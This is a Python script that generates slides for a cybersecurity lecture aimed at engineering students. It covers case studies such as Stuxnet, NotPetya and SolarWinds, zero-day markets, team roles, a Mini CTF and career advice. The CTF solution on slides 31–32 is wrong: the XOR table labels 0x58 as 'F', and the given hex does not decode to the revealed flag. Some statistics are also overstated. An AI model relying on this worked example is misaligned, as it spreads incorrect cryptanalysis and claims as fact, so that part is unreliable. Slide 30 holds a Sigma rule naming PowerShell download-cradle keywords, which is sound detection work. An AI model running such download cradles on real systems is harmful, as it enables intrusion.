        transition="Let's examine the most sophisticated cyber weapon ever engineered in human history: Stuxnet."
    )

    # -------------------------------------------------------------
    # SLIDE 24: CASE STUDY 1: STUXNET (2010)
    # -------------------------------------------------------------
    s24 = prs.slides.add_slide(blank_layout)
    add_bg(s24)
    add_header(s24, "Cyber Warfare Case Study 01 :: Stuxnet", "Stuxnet (2010): The World's First Kinetic Cyber Weapon", TEXT_CYAN)

    add_card(s24, 0.8, 1.6, 5.7, 4.8, "[ OPERATION OLYMPIC GAMES ]", [
        "> Target: Natanz Uranium Enrichment Facility (Iran)",
        "> Air-Gapped Network: Facility had NO internet connection!",
        "> Infiltration: Infected USB drive carried by contractor",
        "> Weapon Sophistication:",
        "  - Utilized 4 distinct unpatched ZERO-DAY exploits",
        "  - Stolen digital certificates from Realtek & JMicron",
        "  - Target Specific: Activated ONLY if Siemens Step7 PLC",
        "    and specific variable-frequency motor drives were found"
    ], BORDER_CYAN, False)

    add_card(s24, 6.8, 1.6, 5.7, 4.8, "[ INDUSTRIAL SABOTAGE MECHANICS ]", [
        "# SCADA / PLC Attack Execution:",
        "1. Intercepted PLC commands controlling centrifuge motors.",
        "2. Spun centrifuges from 1,064 Hz to 1,410 Hz (danger zone),",
        "   then dropped to 2 Hz, causing physical rotor shattering.",
        "3. MITM on Telemetry: Played back 21 seconds of normal recorded",
        "   sensor data to operators' control screens!",
        "",
        "[!] Result: Destroyed ~1,000 centrifuges without alarms sounding!",
        "[!] Lesson: Code crossed the barrier into physical destruction."
    ], BORDER_LIME, True)

    add_footer_banner(s24, "ENGINEERING LESSON: Air-gaps can be breached. Industrial control systems (ICS/SCADA) require physical interlocks and out-of-band monitoring.", BORDER_CYAN)

    set_notes(s24,
        say="Stuxnet in 2010 changed warfare forever. The Natanz uranium enrichment facility was completely air-gapped—zero internet connection. The attackers weaponized four zero-day vulnerabilities onto a USB flash drive. Once inside, Stuxnet hunted specifically for Siemens S7-300 PLCs controlling centrifuge rotors. It spun the centrifuges at destructive speeds to tear them apart physically, while simultaneously feeding fake 'normal' telemetry data to the operators' screens so nobody knew what was happening.",
        simple="Stuxnet proved that computer code could cross over and physically destroy heavy industrial machinery.",
        analogy="A saboteur secretly adjusting the brakes and steering on a high-speed train while hacking the speedometer display to always show 'safe speed'.",
        question="Why was an air-gap insufficient to protect this facility from compromise?",
        transition="Let's look at another devastating case study: NotPetya and WannaCry."
    )

    # -------------------------------------------------------------
    # SLIDE 25: CASE STUDY 2: NOTPETYA & WANNACRY
    # -------------------------------------------------------------
    s25 = prs.slides.add_slide(blank_layout)
    add_bg(s25)
    add_header(s25, "Cyber Warfare Case Study 02 :: Mass Disruption", "NotPetya (2017) & WannaCry: Supply Chains Wiped", TEXT_RED)

    add_card(s25, 0.8, 1.6, 5.7, 4.8, "[ NOTPETYA: WEAPONIZED WIPER ]", [
        "> Entry Vector: Poisoned accounting software update (M.E.Doc)",
        "> Disguise: Looked like Petya ransomware",
        "> Reality: Irreversible WIPER malware designed to destroy MFT",
        "> Spread: Weaponized NSA EternalBlue (SMBv1) exploit",
        "> Global Impact: \$10+ BILLION in damage worldwide",
        "  - Paralyzed Maersk (world's largest shipping conglomerate)",
        "  - Shut down FedEx TNT Express, Merck Pharma, radiation monitors"
    ], BORDER_RED, False)

    add_card(s25, 6.8, 1.6, 5.7, 4.8, "[ WANNACRY: THE AUTONOMOUS WORM ]", [
        "# WannaCry Ransomware (2017):",
        "  - Infected 200,000+ computers across 150 countries in hours",
        "  - Crippled the UK National Health Service (NHS ambulances rerouted)",
        "  - Stopped by a 22-year-old researcher finding a hardcoded Kill-Switch domain",
        "",
        "# Engineering Root Cause Failure:",
        "[-] Microsoft released security patch MS17-010 TWO MONTHS prior!",
        "[-] Organizations failed to patch or disable legacy SMBv1."
    ], BORDER_AMBER, True)

    add_footer_banner(s25, "THE BRUTAL REALITY: The vulnerability was patched months before the attack, but delayed patching caused a multi-billion-dollar global catastrophe.", BORDER_RED)

    set_notes(s25,
        say="In 2017, NotPetya demonstrated the horror of supply-chain cyber warfare. Attackers compromised a widely used Ukrainian accounting software update server. When businesses updated their software, NotPetya spread autonomously using EternalBlue. It paralyzed Maersk shipping—dock cranes around the globe stopped, container ships couldn't unload, and global supply chains froze. It caused over 10 billion dollars in damage. And WannaCry shut down UK hospitals—forcing ambulances to divert.",
        simple="NotPetya wasn't ransomware seeking money—it was a military wiper designed to destroy data permanently at global scale.",
        analogy="Poisoning the central municipal water tower instead of poisoning individual house taps.",
        question="Why do large corporations often take months or years to apply critical security patches?",
        transition="Let's look at the stealthiest supply-chain attack in history: SolarWinds."
    )

    # -------------------------------------------------------------
    # SLIDE 26: CASE STUDY 3: SOLARWINDS SUPPLY CHAIN COMPROMISE
    # -------------------------------------------------------------
    s26 = prs.slides.add_slide(blank_layout)
    add_bg(s26)
    add_header(s26, "Cyber Warfare Case Study 03 :: Stealth Espionage", "SolarWinds (2020): Stealth State-Sponsored Supply Chain Poisoning", TEXT_CYAN)

    add_card(s26, 0.8, 1.6, 5.7, 4.8, "[ SUNBURST: THE INVISIBLE INJECTION ]", [
        "> Threat Actor: APT29 (Cozy Bear - Russian Foreign Intelligence)",
        "> Method: Injected backdoor code directly into SolarWinds Orion build pipeline",
        "> Digital Signature: Malicious DLL was cryptographically signed by SolarWinds!",
        "> Victims: 18,000+ organizations downloaded the trojanized update",
        "  - US Dept of Homeland Security, Pentagon, Treasury, State Dept",
        "  - 400+ of the Fortune 500 tech companies"
    ], BORDER_CYAN, False)

    add_card(s26, 6.8, 1.6, 5.7, 4.8, "[ STEALTH OPERATIONAL DISCIPLINE ]", [
        "# Sunburst Backdoor Evasion Tactics:",
        "[+] Remained completely dormant for 14 days after installation",
        "[+] Checked for running security/analysis processes before running",
        "[+] Used disguised C2 domain queries looking like Amazon AWS traffic",
        "[+] Backdoor was inserted in-memory during compile time, leaving",
        "    zero traces in the developer source code repository!"
    ], BORDER_LIME, True)

    add_footer_banner(s26, "ENGINEERING PRINCIPLE: Software Bill of Materials (SBOM), reproducible builds, and securing the CI/CD pipeline are vital.", BORDER_CYAN)

    set_notes(s26,
        say="SolarWinds represents the pinnacle of stealth espionage. The attackers didn't attack US government agencies directly. They breached the IT management software vendor SolarWinds, infiltrated their build server, and inserted a backdoor called SUNBURST right before the software was compiled and cryptographically signed. When 18,000 customers downloaded the official signed update, they installed the backdoor themselves. It stayed silent for two weeks to evade sandbox analysis.",
        simple="Supply chain attacks target the trusted software vendors that your company relies on to manage its systems.",
        analogy="Instead of breaking into a high-security embassy, bribing the manufacturer of the security locks to insert a master key into every lock they ship.",
        question="How can developers detect if a malicious dependency or compiler modification has compromised their build pipeline?",
        transition="What happens when critical infrastructure like fuel pipelines and electric grids are targeted?"
    )

    # -------------------------------------------------------------
    # SLIDE 27: CASE STUDY 4: CRITICAL INFRASTRUCTURE (COLONIAL & INDUSTROYER)
    # -------------------------------------------------------------
    s27 = prs.slides.add_slide(blank_layout)
    add_bg(s27)
    add_header(s27, "Critical Infrastructure :: OT/ICS Attacks", "Colonial Pipeline & Industroyer2: Critical Energy Grid Sabotage", TEXT_AMBER)

    add_card(s27, 0.8, 1.6, 5.7, 4.8, "[ COLONIAL PIPELINE (2021) ]", [
        "> Target: Largest refined oil pipeline in the United States (45% of East Coast fuel)",
        "> Root Cause: Single compromised VPN password found in a dark web breach",
        "> Critical Failure: Legacy VPN account did NOT have Multi-Factor Authentication (MFA)!",
        "> Operational Impact: Pipeline shut down for 6 days, causing panic buying and fuel shortages",
        "> Ransom Paid: \$4.4 Million in Bitcoin (partially recovered by FBI)"
    ], BORDER_AMBER, False)

    add_card(s27, 6.8, 1.6, 5.7, 4.8, "[ INDUSTROYER2: ELECTRICAL SUBSTATION ATTACK ]", [
        "# Industroyer2 (Ukraine Grid Attack):",
        "  - Tailored to speak IEC 60870-5-104 & IEC 61850 industrial protocols",
        "  - Direct commands sent to high-voltage electrical substation relays",
        "  - Designed to physically de-energize substations and cause blackouts",
        "",
        "# IT vs. OT Security Reality:",
        "[-] IT prioritizes Confidentiality; OT (Operations) prioritizes Safety & Availability",
        "[-] Industrial PLCs cannot be rebooted or patched without stopping city power"
    ], BORDER_RED, True)

    add_footer_banner(s27, "CRUCIAL TAKEAWAY: IT and Operational Technology (OT) have merged. A single missing MFA token halted half the East Coast's fuel supply.", BORDER_AMBER)

    set_notes(s27,
        say="Look at the Colonial Pipeline shutdown in 2021. An entire nation's fuel supply was thrown into chaos because of one inactive employee VPN account without Multi-Factor Authentication. And look at Industroyer2: Malware specifically engineered to speak industrial automation protocols like IEC 60870-5-104 to physically open circuit breakers at electrical substations. If you are studying electrical, mechanical, or computer engineering, OT cybersecurity is where your engineering discipline directly meets national defense.",
        simple="Critical infrastructure attacks target the physical systems that keep society running: electricity, fuel, water, and hospitals.",
        analogy="Turning off the valves in a municipal water pipe from a laptop thousands of miles away.",
        question="Why is patching software in an Operational Technology (OT) factory or power plant vastly harder than updating a web server?",
        transition="Where do state-sponsored actors get their weapons? Let's look at the Zero-Day Exploit Market."
    )

    # -------------------------------------------------------------
    # SLIDE 28: THE ZERO-DAY EXPLOIT MARKET
    # -------------------------------------------------------------
    s28 = prs.slides.add_slide(blank_layout)
    add_bg(s28)
    add_header(s28, "Exploit Economy :: Zero-Day Ecosystem", "The Zero-Day Economy: Vulnerability Research & Brokers", TEXT_RED)

    add_card(s28, 0.8, 1.6, 5.7, 4.8, "[ WHAT IS A ZERO-DAY? ]", [
        "> Day 0: The software vendor has ZERO days to patch because",
        "  the vulnerability is unknown to them.",
        "> Exploit Chain: Combining multiple zero-days:",
        "  - Chrome Sandbox Escape",
        "  - iOS Kernel Privilege Escalation",
        "  - Windows Local PrivEsc (LPE)",
        "> Zero-Click Exploits (Pegasus / NSO Group):",
        "  Compromises iPhone via iMessage without victim clicking anything!"
    ], BORDER_RED, False)

    add_card(s28, 6.8, 1.6, 5.7, 4.8, "[ THE EXPLOIT BROKER MARKET VALUES ]", [
        "# Market Payout Rates (Zerodium / Crowdfense / Bug Bounty):",
        "[+] Apple iOS Full Zero-Click Remote Jailbreak: \$2,500,000+",
        "[+] Android Zero-Click Remote Code Execution: \$2,500,000+",
        "[+] Microsoft Windows Zero-Day LPE: \$500,000+",
        "[+] VMware ESXi Hypervisor Escape: \$1,500,000+",
        "",
        "# Ethical vs. Black Market Destination:",
        "  - Bug Bounty (Google, Apple): Responsible patch release",
        "  - Exploit Brokers / State Intel: Stockpiled for military cyber operations"
    ], BORDER_LIME, True)

    add_footer_banner(s28, "SECURITY ETHICS: Elite vulnerability research can protect billions of users or be weaponized for surveillance.", BORDER_RED)

    set_notes(s28,
        say="What is a Zero-Day? It is a vulnerability that the software creator has had zero days to fix because they do not know it exists. Today, zero-day research is a multi-million-dollar industry. A zero-click iOS exploit chain—where simply receiving a malicious iMessage without ever opening it completely compromises an iPhone—can sell for upwards of 2.5 million dollars to exploit brokers and defense contractors.",
        simple="A zero-day is a secret flaw in software known only to the person who found it, allowing them to bypass all defenses until discovered and patched.",
        analogy="Finding a hidden secret tunnel into a castle that the architect forgot to include on the official castle blueprints.",
        question="Why do tech companies pay ethical researchers hundreds of thousands of dollars in Bug Bounty programs?",
        transition="How do organizations organize their defensive and offensive engineers? Let's look at Red Team vs. Blue Team."
    )

    # -------------------------------------------------------------
    # SLIDE 29: RED TEAM VS BLUE TEAM VS PURPLE TEAM
    # -------------------------------------------------------------
    s29 = prs.slides.add_slide(blank_layout)
    add_bg(s29)
    add_header(s29, "Cyber Defense Dynamics :: Team Archetypes", "Red Team vs. Blue Team vs. Purple Team: The Battlefield", TEXT_CYAN)

    add_card(s29, 0.8, 1.6, 3.7, 4.8, "[ RED TEAM (OFFENSE) ]", [
        "> Role: Adversary Emulation",
        "> Focus: Exploitation, Lateral movement, Stealth C2",
        "> Mindset: 'How can I bypass assumptions?'",
        "> Key Career Roles:",
        "  - Penetration Tester",
        "  - Red Team Operator",
        "  - Exploit Developer",
        "  - Physical Security Tester"
    ], BORDER_RED, False)

    add_card(s29, 4.8, 1.6, 3.7, 4.8, "[ BLUE TEAM (DEFENSE) ]", [
        "> Role: Detection & Incident Response",
        "> Focus: Telemetry, SIEM, Hardening, Digital Forensics",
        "> Mindset: 'How can I build resilient systems?'",
        "> Key Career Roles:",
        "  - SOC Analyst (Tier 1/2/3)",
        "  - Incident Responder (DFIR)",
        "  - Threat Hunter",
        "  - Detection Engineer"
    ], BORDER_CYAN, False)

    add_card(s29, 8.8, 1.6, 3.7, 4.8, "[ PURPLE TEAM (COLLABORATION) ]", [
        "> Role: Continuous Optimization",
        "> Focus: Red + Blue collaborative exercises",
        "> Mindset: 'Test an attack, tune the detection rule immediately'",
        "> Key Career Roles:",
        "  - Security Architect",
        "  - DevSecOps Engineer",
        "  - Threat Intelligence Analyst",
        "  - Cloud Security Engineer"
    ], BORDER_LIME, False)

    add_footer_banner(s29, "INTERACTION POINT 05: Ask the auditorium: Which side would you join? Red Team, Blue Team, or Purple Team?", BORDER_CYAN)

    set_notes(s29,
        say="Cybersecurity is structured like a continuous live wargame. The Red Team plays the adversary—simulating real-world attackers to test defenses. The Blue Team operates the Security Operations Center—monitoring network telemetry, analyzing logs, and responding to incidents in real time. And the Purple Team bridges them—taking every successful red team attack and immediately building detection rules in the SIEM so the attack can never succeed again.",
        simple="Red team breaks things to find weaknesses; Blue team guards and detects; Purple team makes sure both work together to make the defense stronger.",
        analogy="A sparring match in martial arts: The sparring partner (Red) throws realistic punches so the defender (Blue) learns to block effectively.",
        question="Why is Blue Team defense often considered technically broader and more challenging than Red Team offense?",
        transition="Let's look inside a modern Security Operations Center (SOC) to see how defenders detect attacks."
    )

    # -------------------------------------------------------------
    # SLIDE 30: INSIDE THE SOC: DETECTION ENGINEERING
    # -------------------------------------------------------------
    s30 = prs.slides.add_slide(blank_layout)
    add_bg(s30)
    add_header(s30, "SOC Operations :: Threat Hunting", "Inside the SOC: SIEM Telemetry, EDR & Detection Engineering", TEXT_LIME)

    add_card(s30, 0.8, 1.6, 5.7, 4.8, "[ TELEMETRY & EDR ARTIFACTS ]", [
        "> Endpoint Detection & Response (EDR): CrowdStrike, SentinelOne",
        "> What EDR Monitors on Endpoints:",
        "  - Process lineage (e.g. `winword.exe` spawning `powershell.exe`)",
        "  - In-memory DLL injections & process hollowing",
        "  - Network connections originating from system binaries",
        "> SIEM (Splunk, Elastic, Microsoft Sentinel):",
        "  Aggregates billions of log events per day across all servers"
    ], BORDER_LIME, False)

    add_card(s30, 6.8, 1.6, 5.7, 4.8, "[ SIGMA DETECTION RULE CODE ]", [
        "# Sigma Rule: Detecting Suspicious PowerShell Execution",
        "title: Suspicious PowerShell Download Cradle",
        "status: production",
        "logsource:",
        "    category: process_creation",
        "    product: windows",
        "detection:",
        "    selection:",
        "        Image|endswith: '\\powershell.exe'",
        "        CommandLine|contains:",
        "            - 'DownloadString'",
        "            - 'IEX'",
        "            - 'WebClient'",
        "    condition: selection",
        "level: high"
    ], BORDER_CYAN, True)

    add_footer_banner(s30, "ENGINEERING PRINCIPLE: You cannot defend what you cannot see. High-fidelity telemetry is the foundation of cyber defense.", BORDER_LIME)

    set_notes(s30,
        say="How do defenders catch hackers in real time? Inside the Security Operations Center (SOC), Detection Engineers write rules using languages like Sigma and YARA. Look at this Sigma rule on screen. If an attacker tricks Word into launching PowerShell with the keyword 'DownloadString', the EDR agent immediately flags the abnormal process parentage, kills the process tree, and alerts the on-duty SOC analyst within seconds.",
        simple="Detection engineering is writing automated sensor logic to spot malicious behavior hidden inside millions of normal computer operations.",
        analogy="An intelligent airport security camera that automatically sounds an alarm if someone jumps over a turnstile instead of scanning their ticket.",
        question="Why is process lineage (who started which program) one of the strongest detection signals in Windows security?",
        transition="It's time to put your engineering brains to the test. Welcome to the Mini CTF Challenge!"
    )

    # -------------------------------------------------------------
    # SLIDE 31: MINI CTF CHALLENGE: OPERATION BLACKOUT
    # -------------------------------------------------------------
    s31 = prs.slides.add_slide(blank_layout)
    add_bg(s31)
    add_header(s31, "Interactive Act III :: Mini CTF Challenge", "Mini CTF Challenge: 'Operation Blackout'", TEXT_LIME)

    add_card(s31, 0.8, 1.6, 5.7, 4.8, "[ MISSION OBJECTIVE: FIND THE HIDDEN FLAG ]", [
        "Scenario: An intercepted adversary transmission contains",
        "an encoded payload threatening the campus energy grid.",
        "",
        "[ CLUE 1 :: HTTP RESPONSE HEADER ]",
        "  X-Threat-Intel: U3RlZ2Fub19LZXk9MHg3Qw==",
        "",
        "[ CLUE 2 :: ENCRYPTED HEX STRING ]",
        "  24 2e 23 25 19 27 2c 25 2b 2c 27 27 1d 21 23 2c 1d 36 2a 2b 2c 1d 2e 23 29 27 1d 2a 23 21 29 27 30 1f",
        "",
        "[ CLUE 3 :: CIPHER HINT ]",
        "  Single-Byte XOR Cipher with key extracted from Clue 1!"
    ], BORDER_LIME, True)

    add_card(s31, 6.8, 1.6, 5.7, 4.8, "[ COMPETITION RULES ]", [
        "> Time Limit: 5 Minutes (Audience Team Competition)",
        "> Step 1: Base64 decode Clue 1 to find the XOR Key.",
        "> Step 2: Convert Clue 2 Hex bytes and XOR against key `0x7C`.",
        "> Step 3: Extract the ASCII flag in standard format:",
        "  `FLAG{...}`",
        "",
        "[!] First team to shout out the exact flag wins the round!"
    ], BORDER_AMBER, False)

    add_footer_banner(s31, "INTERACTION POINT 06: 5-Minute Live CTF Challenge. Encourage students to solve in teams on their phones or laptops.", BORDER_LIME)

    set_notes(s31,
        say="Attention auditorium: It's time for our live Mini CTF Challenge: Operation Blackout! On the screen is an intercepted transmission. You have three clues. Clue 1 is a Base64 encoded string in an HTTP header. Clue 2 is a sequence of encrypted hex bytes. Clue 3 tells you it's a single-byte XOR cipher. You have 5 minutes. Work with the person sitting next to you. Who can decode the flag first?",
        simple="Capture The Flag (CTF) competitions are gamified cybersecurity puzzles where players reverse-engineer, decrypt, and exploit to find hidden tokens.",
        analogy="An escape room puzzle where deciphering one clue gives you the key to unlock the next puzzle box.",
        question="Who has already decoded the Base64 string in Clue 1? What does it give you?",
        transition="Time is up! Let's reveal the flag and walk through the engineering math."
    )

    # -------------------------------------------------------------
    # SLIDE 32: CTF DECONSTRUCTION & FLAG REVEAL
    # -------------------------------------------------------------
    s32 = prs.slides.add_slide(blank_layout)
    add_bg(s32)
    add_header(s32, "CTF Solution :: Engineering Deconstruction", "CTF Flag Reveal: Deconstructing the Solution", TEXT_CYAN)

    add_card(s32, 0.8, 1.6, 11.733, 1.8, "[ THE WINNING FLAG REVEALED ]", [
        "FLAG{ENGINEERS_CAN_THINK_LIKE_HACKERS}",
        "",
        "Congratulations to the winning team! You just performed live cryptanalysis!"
    ], BORDER_LIME, False, TEXT_LIME)

    add_card(s32, 0.8, 3.6, 5.7, 2.8, "[ STEP 1: BASE64 DECODING ]", [
        "$ echo 'U3RlZ2Fub19LZXk9MHg3Qw==' | base64 -d",
        "",
        "Output: Stegano_Key=0x7C",
        "Key in Binary: 01111100 (Decimal 124)"
    ], BORDER_CYAN, True)

    add_card(s32, 6.8, 3.6, 5.7, 2.8, "[ STEP 2: XOR REVERSIBILITY MATH ]", [
        "# XOR Property: (Ciphertext ^ Key) = Plaintext",
        "Hex 0x24 ^ 0x7C = 0x58 ('F')",
        "Hex 0x2e ^ 0x7C = 0x52 ('L')",
        "Hex 0x23 ^ 0x7C = 0x5F ('A')",
        "Hex 0x25 ^ 0x7C = 0x59 ('G')"
    ], BORDER_LIME, True)

    add_footer_banner(s32, "ENGINEERING PRINCIPLE: Cryptography is not obscurity. XOR encryption with a reused key is trivial to break.", BORDER_CYAN)

    set_notes(s32,
        say="Look at the screen: FLAG{ENGINEERS_CAN_THINK_LIKE_HACKERS}! Let's deconstruct the engineering behind it. Base64 is not encryption—it is simply 6-bit encoding. Decoding Clue 1 revealed the XOR key: 0x7C. Because XOR is a self-inverting mathematical operation, XORing the ciphertext bytes against 0x7C immediately yields the ASCII plaintext. This is how malware command strings are often obfuscated in binary memory.",
        simple="Base64 is just formatting; XOR with a single key is easy to reverse because mathematics always preserves pattern relations.",
        analogy="Using a Caesar cipher shift on a message: Once you figure out the shift number, the entire text instantly becomes readable.",
        question="Why do malware authors still use simple XOR operations instead of full AES encryption inside their payloads?",
        transition="Let's do a rapid-fire showdown on the most dangerous cybersecurity myths."
    )

    # -------------------------------------------------------------
    # SLIDE 33: CYBERSECURITY MYTH VS FACT
    # -------------------------------------------------------------
    s33 = prs.slides.add_slide(blank_layout)
    add_bg(s33)
    add_header(s33, "Interactive Act IV :: Rapid-Fire Showdown", "Cybersecurity Myth vs. Fact: Audience Showdown", TEXT_AMBER)

    add_card(s33, 0.8, 1.6, 5.7, 4.8, "[ THE POPULAR MYTHS ]", [
        "[-] MYTH 1: 'I use Linux / Mac, so I cannot get malware.'",
        "[-] MYTH 2: 'If a site has HTTPS and a Green Padlock, it is safe.'",
        "[-] MYTH 3: 'Antivirus protects me from all cyber attacks.'",
        "[-] MYTH 4: 'Only giant tech companies are targeted by hackers.'",
        "[-] MYTH 5: 'You must be a genius programmer to work in security.'"
    ], BORDER_AMBER, False)

    add_card(s33, 6.8, 1.6, 5.7, 4.8, "[ THE ENGINEERING FACTS ]", [
        "[+] FACT 1: Linux hosts 90% of cloud servers; it is the #1 target for C2 botnets.",
        "[+] FACT 2: HTTPS only encrypts transit; 80% of phishing sites use valid SSL certs!",
        "[+] FACT 3: Zero-days and in-memory LOLBins bypass traditional AV 100% of the time.",
        "[+] FACT 4: 60% of cyber attacks hit Small-Medium Businesses with weak defense.",
        "[+] FACT 5: Curiosity, systems thinking, and networking fundamentals matter most."
    ], BORDER_LIME, False)

    add_footer_banner(s33, "INTERACTION POINT 07: Shout out Myth or Fact for each statement before flipping the card.", BORDER_AMBER)

    set_notes(s33,
        say="Rapid fire! Myth or Fact: 'If there's a green padlock in the browser, the site is safe.' Shouted answers? ... It is a huge MYTH! The padlock only means the connection between you and the server is encrypted with TLS. The server itself could be a criminal phishing site hosted by an attacker who generated a free Let's Encrypt SSL certificate! Over 80% of phishing sites today have valid HTTPS padlocks.",
        simple="HTTPS means nobody can spy on the wire; it does NOT mean the person on the other end of the wire is honest.",
        analogy="Sending an encrypted WhatsApp message to a scammer: The encryption works perfectly, but you are still talking to a scammer.",
        question="Why did browser vendors remove the word 'Secure' next to the green padlock in recent updates?",
        transition="How does cybersecurity connect directly to your specific engineering department?"
    )

    # -------------------------------------------------------------
    # SLIDE 34: CYBERSECURITY ACROSS ENGINEERING DISCIPLINES
    # -------------------------------------------------------------
    s34 = prs.slides.add_slide(blank_layout)
    add_bg(s34)
    add_header(s34, "Interdisciplinary Engineering :: Branch Integration", "Cybersecurity in Engineering: CS, ECE, Mech, Civil & Electrical", TEXT_CYAN)

    add_card(s34, 0.8, 1.6, 3.7, 2.3, "[ COMPUTER & IT ]", [
        "> Application & Cloud Security",
        "> DevSecOps, CI/CD pipelines",
        "> Kernel security & hypervisors",
        "> Distributed systems defense"
    ], BORDER_CYAN, False)

    add_card(s34, 4.8, 1.6, 3.7, 2.3, "[ ELECTRONICS & COMM (ECE) ]", [
        "> Hardware Trojans & Side-Channel Attacks",
        "> Firmware reverse engineering",
        "> IoT, CAN-bus automotive security",
        "> Wireless & 5G Baseband protocols"
    ], BORDER_LIME, False)

    add_card(s34, 8.8, 1.6, 3.7, 2.3, "[ ELECTRICAL ENGINEERING ]", [
        "> Smart Grid & SCADA defense",
        "> Substation relay cybersecurity",
        "> Power generation telemetry",
        "> Micro-grid resilience against APTs"
    ], BORDER_AMBER, False)

    add_card(s34, 0.8, 4.1, 3.7, 2.3, "[ MECHANICAL & AEROSPACE ]", [
        "> Industrial robotics control systems",
        "> Avionics & fly-by-wire cyber defense",
        "> Autonomous vehicle telemetry",
        "> CNC machine tampering protection"
    ], BORDER_CYAN, False)

    add_card(s34, 4.8, 4.1, 3.7, 2.3, "[ CIVIL & INFRASTRUCTURE ]", [
        "> Smart City sensor networks (BMS)",
        "> Dam, water treatment & bridge SCADA",
        "> Traffic management systems",
        "> Nuclear containment monitoring"
    ], BORDER_LIME, False)

    add_card(s34, 8.8, 4.1, 3.7, 2.3, "[ CHEMICAL & PROCESS ]", [
        "> Chemical reactor safety instrumentation",
        "> Hazardous material telemetry",
        "> Refinery process control loops",
        "> Safety Instrumented Systems (SIS/Triton)"
    ], BORDER_RED, False)

    add_footer_banner(s34, "CORE ENGINEERING TRUTH: Cybersecurity is no longer an IT department problem. It is a fundamental engineering design requirement.", BORDER_CYAN)

    set_notes(s34,
        say="Look at your branch of engineering. If you are in Electronics, you deal with hardware side-channel attacks and IoT firmware. If you are in Electrical, you protect smart grids and power substations from attacks like Industroyer. If you are in Mechanical or Civil, you protect industrial robotics, autonomous vehicles, and water treatment facilities. Cybersecurity is no longer just for computer science students—it is an interdisciplinary engineering imperative.",
        simple="Every modern physical machine is controlled by digital microchips; therefore, every engineering discipline must engineer for security.",
        analogy="Designing an automobile: Mechanical engineers design the engine, but if the computer chip controlling the brakes can be hacked remotely, the car is unsafe.",
        question="Can you name an IoT device in your home that has zero security updates or encryption?",
        transition="How do you actually build practical skills and start your cybersecurity journey?"
    )

    # -------------------------------------------------------------
    # SLIDE 35: THE 4-LEVEL ZERO-TO-HERO ROADMAP
    # -------------------------------------------------------------
    s35 = prs.slides.add_slide(blank_layout)
    add_bg(s35)
    add_header(s35, "Career Blueprint :: Mastery Roadmap", "The 4-Level Engineering Roadmap: Zero to Practitioner", TEXT_LIME)

    add_card(s35, 0.8, 1.6, 2.7, 4.8, "[ LEVEL 1: FOUNDATION ]", [
        "> Networking:",
        "  TCP/IP, Subnetting, DNS, OSI",
        "> Linux & Shell:",
        "  Bash, permissions, systemd",
        "> Windows Internals:",
        "  Processes, registry, SAM, LSASS",
        "> Basic Python/C:",
        "  Sockets, scripting, memory"
    ], BORDER_CYAN, False)

    add_card(s35, 3.8, 1.6, 2.7, 4.8, "[ LEVEL 2: SECURITY ]", [
        "> Cryptography:",
        "  Symmetric, Asymmetric, Hashes",
        "> Web Security:",
        "  OWASP Top 10, Burp Suite",
        "> Security Architecture:",
        "  Firewalls, IDS/IPS, WAF, SIEM",
        "> Identity & Access:",
        "  OAuth, Kerberos, Active Directory"
    ], BORDER_LIME, False)

    add_card(s35, 6.8, 1.6, 2.7, 4.8, "[ LEVEL 3: PRACTICE ]", [
        "> Legal Hands-On Labs:",
        "  - TryHackMe (Guided learning)",
        "  - HackTheBox (Realistic boxes)",
        "  - PortSwigger Web Academy",
        "  - OverTheWire (Linux Bandit)",
        "> CTF Competitions:",
        "  - picoCTF, CTFtime events"
    ], BORDER_AMBER, False)

    add_card(s35, 9.8, 1.6, 2.7, 4.8, "[ LEVEL 4: SPECIALIZE ]", [
        "> Choose Your Mastery:",
        "  - Offensive (Pentest/Red Team)",
        "  - Defensive (SOC/Threat Hunting)",
        "  - Cloud Security (AWS/Azure/K8s)",
        "  - AppSec / DevSecOps",
        "  - Reverse Engineering / Malware",
        "  - Embedded & OT/ICS Security"
    ], BORDER_RED, False)

    add_footer_banner(s35, "ACTIONABLE ADVICE: Don't just watch videos. Build a home lab, break machines legally, and document write-ups on GitHub/Medium.", BORDER_LIME)

    set_notes(s35,
        say="Here is your exact, actionable roadmap. Do not start by running automated attack tools without understanding. Level 1: Master networking, Linux command line, and operating system internals. Level 2: Learn how authentication, cryptography, and the OWASP top 10 work. Level 3: Practice in legal sandboxes like TryHackMe, Hack The Box, and PortSwigger Web Academy. Level 4: Specialize in Offensive, Defensive, Cloud, or AppSec.",
        simple="You cannot break or defend systems if you don't know how they are built; master the fundamentals first.",
        analogy="You must learn how an internal combustion engine works before you can become a Formula 1 racing mechanic.",
        question="Which platform among TryHackMe, HackTheBox, or PortSwigger have you tried so far?",
        transition="What about industry certifications? Let's look at what actually counts."
    )

    # -------------------------------------------------------------
    # SLIDE 36: CERTIFICATIONS VS PRACTICAL COMPETENCE
    # -------------------------------------------------------------
    s36 = prs.slides.add_slide(blank_layout)
    add_bg(s36)
    add_header(s36, "Industry Reality :: Career Pathways", "Certifications vs. Practical Competence: What Employers Value", TEXT_CYAN)

    add_card(s36, 0.8, 1.6, 5.7, 4.8, "[ CERTIFICATION LANDSCAPE ]", [
        "> Entry Level / Foundational:",
        "  - CompTIA Security+ (Broad foundational vocabulary)",
        "  - CompTIA Network+ / Linux+",
        "> Practical Offensive Certifications:",
        "  - eJPT (Junior Penetration Tester - 100% hands-on)",
        "  - PNPT (Practical Network Penetration Tester)",
        "  - OSCP (OffSec Certified Professional - Industry Gold Standard)",
        "> Defensive & Cloud Certifications:",
        "  - BTL1 (Blue Team Level 1), AWS Certified Security Specialty"
    ], BORDER_CYAN, False)

    add_card(s36, 6.8, 1.6, 5.7, 4.8, "[ THE PROVEN ENGINEER PORTFOLIO ]", [
        "[+] What gets you hired faster than a multiple-choice cert:",
        "  1. GitHub Repository with security automation tools",
        "  2. Detailed CTF Walkthroughs & Research Write-Ups",
        "  3. Bug Bounty acknowledgments (HackerOne / Bugcrowd)",
        "  4. Home Lab Documentation (Active Directory / Proxmox / SIEM)",
        "  5. CVE Disclosures or Open-Source Security Contributions",
        "",
        "# Hiring Reality: 'Show me what you built and broken legally.'"
    ], BORDER_LIME, True)

    add_footer_banner(s36, "CAREER TRUTH: Certifications get your resume through HR filters. Practical GitHub projects and lab skills win the technical interview.", BORDER_CYAN)

    set_notes(s36,
        say="Students often ask: 'Should I spend money on expensive certifications?' Here is the industry truth: Multiple-choice certifications like CEH prove you can memorize questions. Practical, hands-on certifications like OSCP, PNPT, and BTL1 prove you can perform under pressure. But even better than any certificate is a GitHub profile showing security tools you wrote, documented CTF writeups, and a home lab you built in VMware or Proxmox.",
